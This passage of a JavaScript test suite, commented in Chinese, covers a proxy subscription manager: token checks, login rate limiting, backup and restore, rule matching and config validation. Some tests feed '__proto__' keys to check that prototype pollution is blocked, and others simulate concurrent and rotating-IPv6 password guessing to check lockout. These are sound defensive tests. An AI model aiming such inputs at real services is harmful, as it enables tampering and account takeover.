  const httpCk = T.sessCookie('v', new Request('http://sub.example.com/admin')), localCk = T.sessCookie('v', new Request('http://localhost:8787/admin'))
  ok(/Secure/.test(httpCk) && !/Secure/.test(localCk), '只有本机调试去掉 Secure，线上即便走 http 也带 Secure')
  const page = await T.adminRoute(new Request('https://x/admin'), new URL('https://x/admin'))
  const csp = page.headers.get('Content-Security-Policy') || ''
  ok(/connect-src 'self'/.test(csp) && /frame-ancestors 'none'/.test(csp), '管理端有 CSP（限制外连、禁止嵌套）')
  ok(page.headers.get('Referrer-Policy') === 'no-referrer' && page.headers.get('Cache-Control') === 'no-store', '不外泄 Referer、不缓存')
}

sec('73. 订阅端点：短 token、图标请求、真实用量')
{
  const ev = { waitUntil () {} }
  const st = async u => (await T.handle(new Request(u), ev)).status
  ok(await st('https://x/?token=') === 403, '空 token 直接 403')
  ok(await st('https://x/sub?token=short') === 403, '短于 16 位的 token 直接 403')
  ok(await st('https://x/favicon.ico') === 204, '图标请求不掉进订阅逻辑')
  ok(/Disallow: \//.test(await (await T.handle(new Request('https://x/robots.txt'), ev)).text()), 'robots.txt 禁止收录')
  const prof = { ups: 'all' }
  const ups = [{ id: 'a', enabled: true }, { id: 'b', enabled: true }, { id: 'c', enabled: false }]
  const meta = { a: { up: 1, down: 9, total: 100, expire: 2000 }, b: { up: 0, down: 50, total: 200, expire: 1500 }, c: { up: 0, down: 0, total: 999, expire: 1 } }
  ok(T.usageOf(prof, ups, meta) === 'upload=1; download=59; total=300; expire=1500', '流量相加、到期取最早、停用的源不算')
  ok(T.usageOf({ ups: ['a'] }, ups, meta) === 'upload=1; download=9; total=100; expire=2000', '只算这份订阅包含的机场')
  ok(T.usageOf(prof, ups, {}) === '', '一家都拿不到用量时不编数字')
  // 重置订阅一律换新 token：沿用 SETUP_TOKEN 会让之前因泄露换掉的那个地址重新生效
  const restore = keep70(['profiles'])
  const r = await call70('/api/profiles', { act: 'reset' })
  ok(r.body.ok && r.body.profiles.every(p => /^[A-Za-z0-9_-]{16,64}$/.test(p.token)), '重置订阅后每份都有合法的新 token')
  // 手动部署（没有 SETUP_TOKEN）时默认订阅的 token 是空串：第一次打开订阅页就生成并落库
  delete KV['profiles']
  const g = await call70('/api/profiles')
  ok(g.body.profiles.every(p => /^[A-Za-z0-9_-]{16,64}$/.test(p.token)) && !!KV['profiles'], '默认订阅没有 token 时自动生成一个并保存')
  restore()
}

sec('74. 拉取记录：节流与配额')
{
  const restore = keep70(['hits:p70'])
  delete KV['hits:p70']
  const prof = { id: 'p70' }
  const req = (ua, ip) => new Request('https://x/sub', { headers: { 'User-Agent': ua, 'CF-Connecting-IP': ip } })
  await T.recordHit(prof, req('clash-verge/v2.0.0', '203.0.113.1'), 'clash')
  await T.recordHit(prof, req('clash-verge/v2.0.0', '203.0.113.1'), 'clash')
  let h = JSON.parse(KV['hits:p70'])
  ok(h.list.length === 1 && h.writes === 1, '同一客户端半小时内只记一次')
  await T.recordHit(prof, req('Shadowrocket/2070', '198.51.100.2'), 'shadowrocket')
  h = JSON.parse(KV['hits:p70'])
  ok(h.list.length === 2 && h.list[0].ua.startsWith('Shadowrocket'), '新客户端记在最前面')
  h.writes = 60; KV['hits:p70'] = JSON.stringify(h)
  await T.recordHit(prof, req('curl/8', '192.0.2.9'), 'clash')
  ok(JSON.parse(KV['hits:p70']).list.length === 2, '当天写满 60 次后不再写（防外泄 token 被刷光 KV 配额）')
  restore()
}

sec('75. 规则测试')
{
  const y = T.genClash(false, up, P, LIB, OWN, SET)
  const m = q => T.matchRules(y, q)
  let r = m('https://www.youtube.com/watch?v=1')
  ok(r.q === 'www.youtube.com' && r.target === '📺 YouTube' && r.type === 'DOMAIN-SUFFIX', '网址剥成主机名，命中 YouTube')
  ok(m('youtubei.googleapis.com').target === '📺 YouTube', '具体的 youtubei 先于宽泛的 googleapis')
  r = m('203.0.113.10')
  ok(r.kind === 'ip' && r.target === 'DIRECT' && /IP-CIDR/.test(r.rule), '直连 IP 命中 IP-CIDR')
  ok(m('api.example.com').target === 'DIRECT', '直连域名命中')
  r = m('some-unknown-site.org')
  ok(r.type === 'MATCH' && r.target === '🚀 节点选择', '没命中的落到 MATCH 兜底')
  ok(r.unsure.some(u => u.type === 'GEOSITE') && r.unsure.some(u => u.type === 'GEOIP'), '兜底前的 GEOSITE/GEOIP 列为「判断不了」')
  ok(T.matchHost('[2001:db8::1]:443') === '2001:db8::1' && T.matchHost('user@Example.COM:8080/x') === 'example.com', '主机名提取：IPv6、端口、用户信息')
  ok(T.inCidr4('10.1.2.3', '10.0.0.0/8') && !T.inCidr4('192.0.2.1', '10.0.0.0/8') && T.inCidr4('1.2.3.4', '1.2.3.4'), 'IPv4 CIDR 判断')
  const mem = T.groupMembers(y, '📺 YouTube')
  ok(mem[0] === '🇯🇵 日本' && mem.includes('🚀 节点选择'), '能读出分组成员，第一个是默认项')
  ok(T.groupMembers(y, 'DIRECT').length === 0, 'DIRECT 没有成员')
  const r2 = await call70('/api/match', { q: '' })
  ok(r2.status === 400, '空输入给出提示')
}

sec('76. 订阅预览与策略引用')
{
  const restore = keep70(['profiles', 'lib', 'policies'])
  KV['profiles'] = JSON.stringify([{ id: 'pv', name: '预览', token: 'p'.repeat(20), enabled: true, own: 'all', ups: 'all', regions: 'all', pols: 'all', policies: 'inherit', mode: 'whitelist' }])
  let r = await call70('/api/preview?pf=pv&fmt=clash')
  ok(r.body.ok && r.body.fmt === 'clash' && /^# 订阅由/.test(r.body.body), '预览返回 Clash 配置')
  const sub = await (await T.handle(new Request('https://x/sub?token=' + 'p'.repeat(20), { headers: { 'User-Agent': 'clash-verge/v2' } }), { waitUntil () {} })).text()
  ok(sub === r.body.body, '预览内容与客户端拉到的完全一致')
  r = await call70('/api/preview?pf=pv&fmt=sr')
  ok(r.body.fmt === 'shadowrocket' && /\.conf$/.test(r.body.filename), 'Shadowrocket 预览，文件名带 .conf')
  r = await call70('/api/preview?pf=nope')
  ok(r.status === 404, '不存在的订阅返回 404')
  // 自定义域名集被引用时不能删
  KV['lib'] = JSON.stringify({ c70: { name: '测试集', hint: '', domains: ['a70.example'] } })
  KV['policies'] = JSON.stringify([{ id: 'x', name: '引用者', target: 'all', presets: ['c70'], domains: [], keywords: [], processes: [] }])
  r = await call70('/api/lib', { key: 'c70', act: 'del' })
  ok(r.status === 400 && /引用者/.test(r.body.msg), '被策略引用的自定义集合不能删，并点名是谁在引用')
  r = await call70('/api/lib', { key: '__proto__', name: 'x', domains: ['a.com'] })
  ok(r.status === 400, '集合 key 只接受字母数字')
  const pol = await call70('/api/policies')
  ok(Array.isArray(pol.body.builtin) && pol.body.custom.includes('c70') && (pol.body.refs.c70 || []).includes('引用者'), '策略接口带回内置/自定义/引用信息')
  restore()
}

sec('77. 备份与恢复')
{
  const keys = [...T.BACKUP_KEYS, 'snap:bk1', 'cache:nodes']
  const restore = keep70(keys)
  // 没保存过订阅时，默认订阅的 token 来自 SETUP_TOKEN；测试里没有它，先放一份正常订阅
  KV['profiles'] = JSON.stringify([{ id: 'bkp', name: '备份', token: 'b'.repeat(24), enabled: true, own: 'all', ups: 'all', regions: 'all', pols: 'all', policies: 'inherit' }])
  KV['upstreams'] = JSON.stringify([{ id: 'bk1', name: '备份测试', url: '', enabled: true, auto: false }])
  KV['snap:bk1'] = JSON.stringify({ at: 1, nodes: [{ raw: 'n1' }] })
  KV['settings'] = JSON.stringify({ domain: 'bk.example.com', directDomains: [], directIPs: [], proxyDomains: [] })
  delete KV['chains']
  let r = await call70('/api/backup')
  const bk = r.body.backup
  ok(bk && bk.app === 'cf-sub-worker' && bk.version === 1 && bk.data.settings.domain === 'bk.example.com', '导出包含配置')
  ok(bk.snaps && bk.snaps.bk1 && bk.snaps.bk1.nodes.length === 1, '导出带上订阅源快照')
  ok(!JSON.stringify(bk).includes('auth:'), '备份里没有登录凭据')
  // 改乱之后恢复
  KV['settings'] = JSON.stringify({ domain: 'changed.example.com' })
  KV['chains'] = JSON.stringify([{ id: 'zz' }])
  KV['cache:nodes'] = JSON.stringify({ at: 1, nodes: [] })
  r = await call70('/api/restore', { backup: bk })
  ok(r.body.ok, '恢复成功')
  ok(JSON.parse(KV['settings']).domain === 'bk.example.com', '配置回到备份时的样子')
  ok(KV['chains'] === undefined, '备份里没有的项被删掉（当时用的是默认值）')
  ok(KV['cache:nodes'] === undefined, '恢复后作废节点缓存')
  r = await call70('/api/restore', { backup: { app: 'other', data: {} } })
  ok(r.status === 400, '别的程序的文件被拒')
  r = await call70('/api/restore', { backup: { app: 'cf-sub-worker', version: 1, data: { profiles: 'x' } } })
  ok(r.status === 400 && /格式不对/.test(r.body.msg), '格式不对的项被拒')
  r = await call70('/api/restore', { backup: { app: 'cf-sub-worker', version: 1, data: { profiles: [{ token: 'short', enabled: true }] } } })
  ok(r.status === 400 && /掉线/.test(r.body.msg), '没有可用订阅的备份被拒')
  r = await call70('/api/restore', { backup: { app: 'cf-sub-worker', version: 1, data: {} } })
  ok(r.status === 400 && /掉线/.test(r.body.msg), '完全不含订阅的备份被拒（否则会删掉现有订阅）')
  r = await call70('/api/restore', { backup: JSON.parse('{"app":"cf-sub-worker","version":1,"data":{"__proto__":{},"profiles":[]}}') })
  ok(r.status === 400 && /不认识/.test(r.body.msg || ''), '键名是 __proto__ 的备份返回 400 而不是抛异常')
  // 从没保存过订阅时，导出的是实际生效的订阅（带着 token），换个账号恢复后地址照样能用
  delete KV['profiles']
  r = await call70('/api/backup')
  ok(Array.isArray(r.body.backup.data.profiles) && r.body.backup.data.profiles.length === 1, '没保存过的默认订阅也会导出')
  restore()
}

sec('78. 接口健壮性')
{
  const restore = keep70(['overrides', 'nodes', 'policies', 'profiles'])
  let r = await call70('/api/node', { key: '__proto__', name: 'X', off: true })
  ok(r.status === 400 && ({}).off === undefined && ({}).name === undefined, '__proto__ 当 key 被拒，原型链没被污染')
  // 最后一个自有节点也能删（只用机场的人本来就不需要它）
  KV['nodes'] = JSON.stringify({ only: { name: '唯一', type: 'hysteria2', s: 'h.example.com', p: 443, u: 'pw' } })
  KV['policies'] = JSON.stringify([{ id: 'a', name: 'A', target: 'all', presets: ['youtube'] }])
  KV['profiles'] = JSON.stringify([{ id: 'm', name: 'M', token: 'm'.repeat(20), enabled: true, own: 'all', ups: 'all', regions: 'all', pols: 'all', policies: 'inherit' }])
  r = await call70('/api/own', { own: {} })
  ok(r.body.ok, '能删掉最后一个自有节点')
  // 恢复默认（清空）也得过悬空引用检查
  KV['nodes'] = JSON.stringify({ only: { name: '唯一', type: 'hysteria2', s: 'h.example.com', p: 443, u: 'pw' } })
  KV['policies'] = JSON.stringify([{ id: 'a', name: 'A', target: 'own:only', presets: ['youtube'] }])
  r = await call70('/api/own', { act: 'reset' })
  ok(r.status === 400 && /仍引用/.test(r.body.msg), '恢复默认同样检查策略引用，不再绕过')
  r = await call70('/api/own', { own: { a: null } })
  ok(r.status === 400, '节点数据不是对象时返回 400 而不是抛异常')
  r = await call70('/api/own')
  ok(r.body.links && /^hysteria2:\/\//.test(r.body.links.only || ''), '自有节点接口带回分享链接')
  // 严格策略的自建目标被订阅排除时要能点名
  const lost = T.strictLost({ own: [], pols: 'all', policies: 'inherit' }, [{ id: 'g', name: '🔍 G', strict: true, target: 'own:x' }, { id: 'y', name: 'Y', strict: false, target: 'own:x' }])
  ok(lost.length === 1 && lost[0] === '🔍 G', '不含自建节点的订阅，严格策略被点名（非严格的不算）')
  ok(T.strictLost({ own: 'all', pols: 'all', policies: 'inherit' }, [{ id: 'g', name: 'G', strict: true, target: 'own:x' }]).length === 0, '包含该节点时不报')
  // 订阅编辑器的可选项：订阅勾过、眼下没节点的地区，以及停用的策略，都得列出来 ——
  // 编辑器里没有这个选项，保存一次勾选就悄悄丢了
  KV['profiles'] = JSON.stringify([{ id: 'm', name: 'M', token: 'm'.repeat(20), enabled: true, own: 'all', ups: 'all', regions: ['kz'], pols: ['off1'], policies: 'inherit' }])
  KV['policies'] = JSON.stringify([{ id: 'off1', name: '停用的', enabled: false, target: 'all', presets: ['youtube'] }, { id: 'on1', name: '启用的', target: 'all', presets: ['media'] }])
  r = await call70('/api/profiles')
  const ro = r.body.opts.regions.find(x => x.v === 'kz')
  ok(ro && /当前无节点/.test(ro.label), '勾过但没节点的地区仍可选，并标明当前无节点')
  const po = r.body.opts.pols.find(x => x.v === 'off1')
  ok(po && /已停用/.test(po.label), '停用的策略仍可选，并标明已停用')
  restore()
}

sec('79. 管理端结构')
{
  const ui = T.adminHTML(true, true)
  for (const [k, n] of [['node', '节点'], ['sub', '订阅'], ['pol', '分流策略'], ['lib', '域名库'], ['set', '设置']])
    ok(ui.includes(`['${k}','${n}']`), `有「${n}」页`)
  ok(/history\.replaceState\(null, '', '#' \+ t\)/.test(ui) && /addEventListener\('hashchange'/.test(ui), '当前页记在地址栏 #，刷新不丢')
  // 主题要在首帧前定下来，放在 head 里单独一段脚本；它也得是合法 JS
  const boot = (ui.match(/<script id="boot">([\s\S]*?)<\/script>/) || [])[1]
  let err = ''
  try { new Function(boot) } catch (e) { err = e.message }
  ok(!!boot && !err, 'head 里的主题脚本存在且语法正确' + (err ? '：' + err : ''))
  ok(/:root\[data-theme="dark"\]\{/.test(ui), '暗色主题由 data-theme 切换，可手动覆盖系统设置')
  ok(/@media \(max-width:640px\)/.test(ui) && /@media \(hover:none\)\{\.nd \.act\{opacity:1/.test(ui), '窄屏布局与触屏常驻操作按钮')
  ok(/function qrMatrix\(text\)/.test(ui) && /function qrSVG\(text, opts\)/.test(ui), '内置二维码生成')
  ok(/shadowrocket:\/\/add\/sub:\/\//.test(ui) && /clash:\/\/install-config\?url=/.test(ui) && /sing-box:\/\/import-remote-profile\?url=/.test(ui), '三种客户端的一键导入')
  ok(/window\.previewSub/.test(ui) && /window\.runMatch/.test(ui) && /window\.exportBackup/.test(ui) && /window\.importBackup/.test(ui), '预览、规则测试、备份恢复入口齐全')
  ok(!/onclick="resetOwn\(\)"/.test(ui), '去掉了一键清空自有节点的按钮')
  ok(/grip\.addEventListener\('pointerdown'/.test(ui), '触屏也能拖拽排序')
  ok(/function maskUrl/.test(ui) && /esc\(maskUrl\(u\.url\)\)/.test(ui), '机场订阅地址展示时打码')
}

sec('80. 管理端的纯函数')
{
  // 从生成的前端脚本里把函数源码取出来单独执行：它们只用字符串运算，不碰 DOM
  const ui = T.adminHTML(true, true)
  const js = ui.slice(ui.indexOf('<script>'), ui.lastIndexOf('</script>'))
  const grab = name => {
    const i = js.indexOf('\nfunction ' + name + '(')
    const j = js.indexOf('\n}\n', i)
    return new Function(js.slice(i, j + 2) + '\nreturn ' + name)()
  }
  const maskUrl = grab('maskUrl'), clientName = grab('clientName'), flagOf = grab('flagOf')
  const m1 = maskUrl('https://a.example.com/api/v1/client/subscribe?token=abcdef1234567890&flag=clash')
  ok(m1 === 'https://a.example.com/api/v1/client/subscribe?token=abcd…890&flag=clash', '查询参数里的长 token 打码，短参数保留：' + m1)
  const m2 = maskUrl('https://x.example/sub/AbCdEfGhIjKlMnOpQrStUv?x=1')
  ok(m2 === 'https://x.example/sub/AbCd…tUv?x=1', '路径里像 token 的长段打码：' + m2)
  ok(maskUrl('https://short.example/s?a=1') === 'https://short.example/s?a=1', '没有长 token 的地址原样显示')
  ok(clientName('clash-verge/v2.0.4') === 'Clash Verge 2.0.4', '认出 Clash Verge 与版本')
  ok(clientName('ClashMetaForAndroid/2.11.1.Meta') === 'Clash Meta 2.11.1', '认出 Clash Meta for Android')
  ok(clientName('SFI/1.12.1 (Build 1; sing-box 1.12.1)') === 'sing-box 1.12.1', '认出 sing-box 官方客户端')
  ok(/^Shadowrocket/.test(clientName('Shadowrocket/2070 CFNetwork/1498.700.2 Darwin/24.1.0')), '认出 Shadowrocket')
  ok(clientName('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36') === '浏览器', '浏览器不带版本号')
  ok(clientName('') === '未知客户端', '没有 UA 时给出说明')
  ok(flagOf('jp') === '🇯🇵' && flagOf('US') === '🇺🇸', '国家码转国旗')
  ok(flagOf('') === '' && flagOf('x') === '' && flagOf('USA') === '', '不合法的国家码不生成乱码')
}

sec('81. Reality 公钥格式')
{
  // mihomo 与 sing-box 都按 32 字节 base64url 解公钥；有一个节点不合格，mihomo 就拒绝整份配置
  const good = 'A'.repeat(43)
  ok(T.realityOk(good, '0123456789abcdef') && T.realityOk(good, '') && T.realityOk(good, 'ab'), '43 位 base64url 公钥 + 合法 short-id 通过')
  ok(!T.realityOk('A'.repeat(42), '') && !T.realityOk('A'.repeat(44), '') && !T.realityOk('A'.repeat(42) + '=', ''), '长度不对的公钥被拒')
  ok(!T.realityOk('A'.repeat(42) + '+', '') && !T.realityOk('A'.repeat(42) + '/', ''), '标准 base64 的 + / 被拒（要 URL 安全字符集）')
  ok(!T.realityOk(good, 'abc') && !T.realityOk(good, '0123456789abcdef00') && !T.realityOk(good, 'zz'), '奇数位、超过 16 位、非十六进制的 short-id 被拒')
  const feed = [
    `  - { name: 日本-好, type: vless, server: a.example.invalid, port: 443, uuid: 11111111-2222-3333-4444-555555555555, tls: true, reality-opts: { public-key: ${good}, short-id: "ab" } }`,
    `  - { name: 日本-坏, type: vless, server: b.example.invalid, port: 443, uuid: 11111111-2222-3333-4444-555555555555, tls: true, reality-opts: { public-key: SHORTKEY, short-id: "ab" } }`,
    `  - { name: 日本-普通, type: trojan, server: c.example.invalid, port: 443, password: x }`
  ].join('\n')
  const got = T.splitFeed(feed).nodes.map(n => n._name)
  ok(got.includes('日本-好') && got.includes('日本-普通') && !got.includes('日本-坏'), '解析时剔除公钥写坏的节点，其它节点照常：' + got.join('、'))
  // 升级前存下的缓存与快照没经过新解析器，取出来用时也要过滤
  const legacy = [{ up: 'u', upName: 'U', raw: '日本-坏', region: 'jp', kv: { type: 'vless', 'reality-opts': '{ public-key: SHORTKEY, short-id: ab }' } },
                  { up: 'u', upName: 'U', raw: '日本-好', region: 'jp', kv: { type: 'vless', 'reality-opts': `{ public-key: ${good}, short-id: ab }` } }]
  ok(T.applyNaming(legacy, {}).map(n => n.raw).join() === '日本-好', '缓存 / 快照里的旧节点在使用时同样被剔除')
  const restore = keep70(['nodes', 'policies', 'profiles'])
  // 默认策略指着 usV2 等自有节点，不先换掉的话保存会被悬空引用检查拦下
  KV['policies'] = JSON.stringify([{ id: 'a', name: 'A', target: 'all', presets: ['youtube'] }])
  KV['profiles'] = JSON.stringify([{ id: 'm', name: 'M', token: 'm'.repeat(20), enabled: true, own: 'all', ups: 'all', regions: 'all', pols: 'all', policies: 'inherit' }])
  const base = { name: '坏公钥', type: 'vless', s: 'a.example.com', p: 443, u: '11111111-2222-3333-4444-555555555555', sni: 'www.example.com', net: 'tcp' }
  let r = await call70('/api/own', { own: { bad: { ...base, pk: 'A'.repeat(42), sid: 'ab' } } })
  ok(r.status === 400 && /43 位/.test(r.body.msg), '保存自有节点时拦下长度不对的公钥，并说明应是几位')
  r = await call70('/api/own', { own: { bad: { ...base, pk: good, sid: 'abc' } } })
  ok(r.status === 400 && /ShortId/.test(r.body.msg), '保存自有节点时拦下格式不对的 ShortId')
  r = await call70('/api/own', { own: { ok1: { ...base, pk: good, sid: 'ab' } } })
  ok(r.body.ok, '格式正确的自有节点正常保存')
  restore()
}

sec('82. 第二轮审查的回归')
{
  // IPv6 按 /64 计数：同一段里换地址绕不过限速
  ok(T.ipBucket('2001:db8:1:2:3:4:5:6') === '2001:db8:1:2::/64' && T.ipBucket('2001:0db8:0001:0002::9') === '2001:db8:1:2::/64', 'IPv6 取前 64 位')
  ok(T.ipBucket('2001:db8::1') === '2001:db8:0:0::/64' && T.ipBucket('203.0.113.9') === '203.0.113.9', '压缩写法展开，IPv4 原样')
  const restore = keep70(['auth:password', 'auth:secret', 'hits:c82'])
  KV['auth:password'] = JSON.stringify(await T.hashPassword('right-pass-1'))
  const tryLogin = (pw, ip) => T.adminRoute(new Request('https://x/admin/login', { method: 'POST', headers: { 'Content-Type': 'application/json', 'CF-Connecting-IP': ip }, body: JSON.stringify({ password: pw }) }), new URL('https://x/admin/login')).then(r => r.status)
  // 并发：同一时刻 12 个错误密码，最多 5 个能进门去算哈希
  const st = await Promise.all(Array.from({ length: 12 }, (_, i) => tryLogin('wrong-' + i, '198.51.100.82')))
  ok(st.filter(x => x === 401).length <= 5 && st.filter(x => x === 429).length >= 7, `并发猜密码只放进 5 个（401×${st.filter(x => x === 401).length}，429×${st.filter(x => x === 429).length}）`)
  // 同一 /64 里换地址也算同一个人
  for (let i = 0; i < 5; i++) await tryLogin('bad', '2001:db8:82:1::' + (i + 1))
  ok(await tryLogin('right-pass-1', '2001:db8:82:1::99') === 429, '同一 /64 段换地址绕不过锁定')
  ok(await tryLogin('right-pass-1', '2001:db8:82:2::1') === 200, '别的 /64 段不受影响')
  // 限速不写 KV：失败再多，KV 里也不多一个 key
  const before = Object.keys(KV).length
  for (let i = 0; i < 3; i++) await tryLogin('bad', '192.0.2.' + (80 + i))
  ok(Object.keys(KV).length === before, '密码错误不产生任何 KV 写入')
  // 改密码时猜旧密码同样计入限速
  const exp = String(Date.now() + 3600e3)
  const ck = 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp))
  const chg = pw => T.apiRoute(new Request('https://x/api/password', { method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: ck, 'CF-Connecting-IP': '198.51.100.83' }, body: JSON.stringify({ oldPassword: pw, newPassword: 'another-pass-2' }) }), new URL('https://x/api/password'), null).then(r => r.status)
  for (let i = 0; i < 5; i++) await chg('guess-' + i)
  ok(await chg('right-pass-1') === 429, '拿到 cookie 也不能无限次猜旧密码')
  // 拉取记录：并发 80 个不同客户端，写入次数仍然守住每日上限
  delete KV['hits:c82']
  await Promise.all(Array.from({ length: 80 }, (_, i) => T.recordHit({ id: 'c82' }, new Request('https://x/sub', { headers: { 'User-Agent': 'client-' + i, 'CF-Connecting-IP': '203.0.113.' + (i % 250) } }), 'clash')))
  const h = JSON.parse(KV['hits:c82'])
  ok(h.writes === 60 && h.list.length === 12, `并发下每日上限照样生效（写了 ${h.writes} 次，保留 ${h.list.length} 条）`)
  restore()

  // 规则测试：关键词不分大小写（mihomo 会转小写），并说明规则来自哪里
  const y = ['rules:', '  - DOMAIN-KEYWORD,GitHub,🧪 K', '  - DOMAIN-SUFFIX,github.com,⚙️ 开发者', '  - MATCH,🚀 节点选择'].join('\n')
  ok(T.matchRules('\n' + y, 'api.github.com').target === '🧪 K', '关键词按不分大小写匹配')
  const src = await T.ruleSource({ type: 'DOMAIN-SUFFIX', value: 'youtube.com', target: '📺 YouTube' }, { policies: 'inherit', pols: 'all' })
  ok(src.kind === 'policy' && src.policy === '📺 YouTube' && (src.sets || []).includes('YouTube'), '说明命中的规则来自哪条策略、哪个域名集')
  const r0 = await call70('/api/match', { q: 'http://' })
  ok(r0.status === 400, '只有协议头、没有主机名的输入返回 400')

  // VLESS + WebSocket + TLS 的分享链接导入成 ws 自有节点，而不是一个缺公钥的 tcp 节点
  const ws = T.shareToOwn('vless://11111111-2222-3333-4444-555555555555@cdn.example.com:443?encryption=none&security=tls&sni=cdn.example.com&type=ws&host=h.example.com&path=%2Fvl#CDN')
  ok(ws && ws.node.net === 'ws' && ws.node.path === '/vl' && ws.node.host === 'h.example.com' && !ws.node.warn, 'ws 链接导入为 WebSocket 自有节点，带路径与 Host')
  const rt = T.shareToOwn('vless://11111111-2222-3333-4444-555555555555@r.example.com:443?security=reality&pbk=' + 'A'.repeat(43) + '&sid=ab&type=tcp&flow=xtls-rprx-vision#R')
  ok(rt && rt.node.net === 'tcp' && rt.node.flow === 'xtls-rprx-vision' && rt.node.pk.length === 43, 'Reality 链接照旧导入为 tcp + Vision')
  const ui = T.adminHTML(true, true)
  ok(/\{v:'ws',label:'WebSocket \+ TLS（可套 CDN）'\}/.test(ui) && /id="opath"/.test(ui) && /id="ohost"/.test(ui), '自有节点表单可选 WebSocket，并有路径与 Host 输入框')
}

sec('55. 粘贴导入的订阅源可以只改名字')
{
  // 这类源本来就没有链接，以前改个名字也被「链接和内容至少填一个」拦住
  const ui = T.adminHTML(true, true)
  ok(/if \(!url && !text && u\.url\) return/.test(ui), '只有原本有链接却被清空时才拦')
  // 前端放行之后，服务端也得真的接得住：不带链接和内容的 edit 只改名字
  const exp = String(Date.now() + 3600e3)
  const cookie = 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp))
  const saved = KV['upstreams']
  KV['upstreams'] = JSON.stringify([{ id: 'pp1', name: '粘贴源', url: '', enabled: true, auto: false }])
  const req = new Request('https://x/api/upstreams', {
    method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: cookie },
    body: JSON.stringify({ act: 'edit', id: 'pp1', name: '改过的名字', url: '', auto: false, text: '' }),
  })
  const r = await (await T.apiRoute(req, new URL('https://x/api/upstreams'), null)).json()
  ok(r.ok && r.up && r.up.name === '改过的名字' && r.up.url === '', '服务端接受只改名字，链接保持为空')
  if (saved === undefined) delete KV['upstreams']; else KV['upstreams'] = saved
}

// ====== 以下为配置生成审查（56 起）的回归测试 ======
// sing-box 1.12 ~ 1.14 的结构校验：只查会让 sing-box 拒绝加载整份配置的问题。
// 本机没有 sing-box 二进制，规则按官方源码核对（option/*.go、deprecated/constants.go）。
function sbCheck(text) {
  const errs = [], E = m => errs.push(m)
  let c
  try { c = JSON.parse(text) } catch (e) { return ['JSON 解析失败: ' + e.message] }
  const walk = (o, path, fn) => {
    if (Array.isArray(o)) o.forEach((x, i) => walk(x, `${path}[${i}]`, fn))
    else if (o && typeof o === 'object') for (const [k, v] of Object.entries(o)) { fn(k, v, path); walk(v, `${path}.${k}`, fn) }
  }
  walk(c, '', (k, v, p) => { if (k === 'geoip' || k === 'geosite' || k === 'source_geoip') E(`${p}.${k}: geoip/geosite 在 1.12 已移除`) })
  const outs = c.outbounds || [], tags = new Map()
  for (const o of outs) { if (tags.has(o.tag)) E(`outbound tag 重复: ${o.tag}`); tags.set(o.tag, o) }
  const OUT_TYPES = new Set(['direct', 'block', 'selector', 'urltest', 'vless', 'vmess', 'trojan', 'shadowsocks', 'hysteria2', 'anytls'])
  const TR = new Set(['http', 'ws', 'quic', 'grpc', 'httpupgrade'])
  const UTLS = new Set(['chrome', 'chrome_psk', 'chrome_psk_shuffle', 'chrome_padding_psk_shuffle', 'chrome_pq', 'chrome_pq_psk', 'firefox', 'edge', 'safari', '360', 'qq', 'ios', 'android', 'random', 'randomized'])
  const SS = new Set(['aes-128-gcm', 'aes-192-gcm', 'aes-256-gcm', 'chacha20-ietf-poly1305', 'xchacha20-ietf-poly1305', '2022-blake3-aes-128-gcm', '2022-blake3-aes-256-gcm', '2022-blake3-chacha20-poly1305', 'aes-128-ctr', 'aes-192-ctr', 'aes-256-ctr', 'aes-128-cfb', 'aes-192-cfb', 'aes-256-cfb', 'rc4-md5', 'chacha20-ietf', 'xchacha20', 'none'])
  const VM = new Set(['auto', 'none', 'zero', 'aes-128-cfb', 'aes-128-gcm', 'chacha20-poly1305'])
  const emptyDirect = t => { const o = tags.get(t); return o && o.type === 'direct' && Object.keys(o).every(k => k === 'type' || k === 'tag') }
  for (const o of outs) {
    const w = `outbound ${o.tag}`
    if (!OUT_TYPES.has(o.type)) E(`${w}: 不支持的 type ${o.type}`)
    if (o.type === 'selector' || o.type === 'urltest') {
      if (!(o.outbounds || []).length) E(`${w}: 分组没有成员`)
      for (const x of o.outbounds || []) if (!tags.has(x)) E(`${w}: 成员 ${x} 不存在`)
      continue
    }
    if (o.detour !== undefined && !tags.has(o.detour)) E(`${w}: detour ${o.detour} 不存在`)
    if (o.detour !== undefined && emptyDirect(o.detour)) E(`${w}: detour 指向空的 direct`)
    if (!['direct', 'block'].includes(o.type)) {
      if (!o.server) E(`${w}: 缺 server`)
      if (!(o.server_port > 0 && o.server_port < 65536)) E(`${w}: server_port 非法`)
    }
    if (o.transport && !TR.has(o.transport.type)) E(`${w}: transport.type ${o.transport.type} 不被支持`)
    if (o.transport && o.transport.type === 'http' && o.transport.host !== undefined && !Array.isArray(o.transport.host)) E(`${w}: http transport 的 host 必须是数组`)
    const tls = o.tls
    if (tls && tls.utls && tls.utls.enabled && !UTLS.has(tls.utls.fingerprint)) E(`${w}: 未知 uTLS 指纹 ${tls.utls.fingerprint}`)
    if (tls && tls.reality && tls.reality.enabled && !(tls.utls && tls.utls.enabled)) E(`${w}: reality 缺 utls`)
    if (['hysteria2', 'anytls', 'trojan'].includes(o.type) && !(tls && tls.enabled)) E(`${w}: 必须开 TLS`)
    if (o.type === 'vless' && o.flow && o.flow !== 'xtls-rprx-vision') E(`${w}: 不支持的 flow ${o.flow}`)
    if (o.type === 'vmess' && !VM.has(o.security)) E(`${w}: 不支持的 security ${o.security}`)
    if (o.type === 'hysteria2' && o.obfs && (o.obfs.type !== 'salamander' || !o.obfs.password)) E(`${w}: obfs 不完整或类型不支持`)
    if (o.type === 'hysteria2') for (const p of o.server_ports || []) if (!/^\d+:\d+$/.test(p)) E(`${w}: server_ports 格式 ${p}`)
    if (o.type === 'shadowsocks' && !SS.has(o.method)) E(`${w}: 不支持的 method ${o.method}`)
    if (o.type === 'shadowsocks' && o.plugin && !['obfs-local', 'v2ray-plugin'].includes(o.plugin)) E(`${w}: 不支持的插件 ${o.plugin}`)
  }
  for (const i of c.inbounds || []) {
    for (const k of ['sniff', 'sniff_override_destination', 'sniff_timeout', 'domain_strategy', 'inet4_address', 'inet6_address'])
      if (k in i) E(`inbound ${i.tag}: 旧字段 ${k}（1.13 起报错）`)
    if (i.type === 'tun' && !(i.address || []).length) E('tun 缺 address')
  }
  const dns = c.dns || {}
